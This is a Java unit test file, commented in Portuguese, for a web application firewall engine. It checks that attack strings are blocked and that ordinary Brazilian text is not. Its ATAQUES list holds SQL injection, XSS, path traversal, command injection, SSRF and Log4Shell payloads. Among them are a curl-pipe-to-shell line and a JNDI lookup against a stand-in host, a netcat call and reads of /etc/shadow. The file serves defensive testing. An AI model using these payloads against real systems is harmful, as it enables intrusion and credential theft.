package br.com.raffadevs.escudo.waf;

import br.com.raffadevs.escudo.waf.Regra.Alvo;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class MotorWafTest {

    private static final int LIMIAR = 5;
    private final MotorWaf motor = new MotorWaf();

    /** Payloads reais de ataque, incluindo variações de evasão. Todos precisam ser bloqueados. */
    private static final List<String> ATAQUES = List.of(
            // SQL injection
            "' OR '1'='1",
            "admin'--",
            "1' or 1=1 -- ",
            "1 UNION SELECT username, password FROM users",
            "1 UnIoN/**/SeLeCt null,version()",
            "1%2527%2520OR%25201%253D1",
            "'; DROP TABLE clientes; --",
            "1 AND SLEEP(5)",
            "1'; WAITFOR DELAY '0:0:5'--",
            "1 union all select table_name from information_schema.tables",
            "1 and extractvalue(1,concat(0x7e,version()))",
            // XSS
            "<script>alert(document.cookie)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
            "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
            "javascript:alert(1)",
            "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
            "<details open ontoggle=alert(1)>",
            "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
            "＜script＞alert(1)＜/script＞",
            // Path traversal
            "../../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "..\\..\\windows\\win.ini",
            "/app/../.env",
            // Command injection
            "127.0.0.1; cat /etc/shadow",
            "x && whoami",
            "nome=$(id)",
            "a | nc 10.0.0.1 4444",
            "`curl http://evil.example/x.sh | sh`",
            // SSRF
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "file:///etc/passwd",
            "gopher://127.0.0.1:6379/_FLUSHALL",
            // Log4Shell
            "${jndi:ldap://evil.example/a}",
            "${${lower:j}ndi:ldap://evil.example/a}"
    );

    /** Textos legítimos que um sistema real recebe. Nenhum pode ser bloqueado (falso positivo). */
    private static final List<String> LEGITIMOS = List.of(
            "Rafael Martins",
            "João D'Ávila",
            "Rua São José, 123 - Centro, Manaus/AM",
            "O pedido foi feito em 12/10/2026 e entregue em 15/10/2026.",
            "Preciso selecionar a melhor opção: union de tabelas ou join?",
            "Quero saber se 2 = 2 nessa planilha",
            "Ela disse: 'tudo bem' and depois saiu",
            "Valor total: R$ 1.250,00 (10% de desconto)",
            "{\"nome\":\"Teclado\",\"preco\":199.9,\"tags\":[\"usb\",\"abnt2\"]}",
            "email=rafa@example.com&senha=Abc!2026#forte",
            "Comentário: adorei o produto <3",
            "Use a fórmula =SOMA(A1:A10) no Excel",
            "/api/protegido/produtos/42",
            "Meu script de backup roda todo dia às 2h",
            "Seleção brasileira e a união do grupo",
            "Ligar para (92) 99999-0000 ou mandar e-mail",
            "C:\\Users\\rafael\\Documentos\\relatorio.pdf"
    );

    @Test
    void bloqueiaTodosOsAtaquesConhecidos() {
        List<String> passaram = new ArrayList<>();
        for (String ataque : ATAQUES) {
            MotorWaf.ResultadoAnalise r = motor.analisar(Map.of(Alvo.QUERY, List.of(ataque)));
            if (!r.ultrapassou(LIMIAR)) {
                passaram.add(ataque + " (pontuação " + r.pontuacao() + ")");
            }
        }
        assertTrue(passaram.isEmpty(), "Ataques que passaram: " + passaram);
    }

    @Test
    void naoBloqueiaTextoLegitimo() {
        List<String> bloqueados = new ArrayList<>();
        for (String texto : LEGITIMOS) {
            MotorWaf.ResultadoAnalise r = motor.analisar(Map.of(Alvo.CORPO, List.of(texto)));
            if (r.ultrapassou(LIMIAR)) {
                bloqueados.add(texto + " -> " + r.ocorrencias());
            }
        }
        assertTrue(bloqueados.isEmpty(), "Falsos positivos: " + bloqueados);
    }

    @Test
    void indicioFracoIsoladoNaoBloqueia() {
        MotorWaf.ResultadoAnalise r = motor.analisar(Map.of(Alvo.CORPO, List.of("veja a <img> do produto")));
        assertTrue(r.pontuacao() > 0, "A tag <img> deveria somar pontos");
        assertFalse(r.ultrapassou(LIMIAR));
    }

    @Test
    void regraPontuaUmaVezPorRequisicao() {
        MotorWaf.ResultadoAnalise r = motor.analisar(Map.of(Alvo.QUERY,
                List.of("<script>a</script>", "<script>b</script>", "<script>c</script>")));
        assertEquals(1, r.ocorrencias().stream().filter(o -> o.regraId().equals("XSS-001")).count());
    }

    @Test
    void userAgentDeScannerSoValeNoCabecalhoUserAgent() {
        assertTrue(motor.analisar(Map.of(Alvo.USER_AGENT, List.of("sqlmap/1.7.2#stable (https://sqlmap.org)")))
                .ultrapassou(LIMIAR));
        assertFalse(motor.analisar(Map.of(Alvo.CORPO, List.of("Estou estudando o nmap para a prova")))
                .ultrapassou(LIMIAR));
    }

    @Test
    void valorGiganteNaoTravaOMotor() {
        String enorme = "a".repeat(2_000_000) + "' or '1'='1";
        long inicio = System.nanoTime();
        motor.analisar(Map.of(Alvo.CORPO, List.of(enorme)));
        long ms = (System.nanoTime() - inicio) / 1_000_000;
        assertTrue(ms < 2_000, "Análise demorou " + ms + " ms");
    }
}
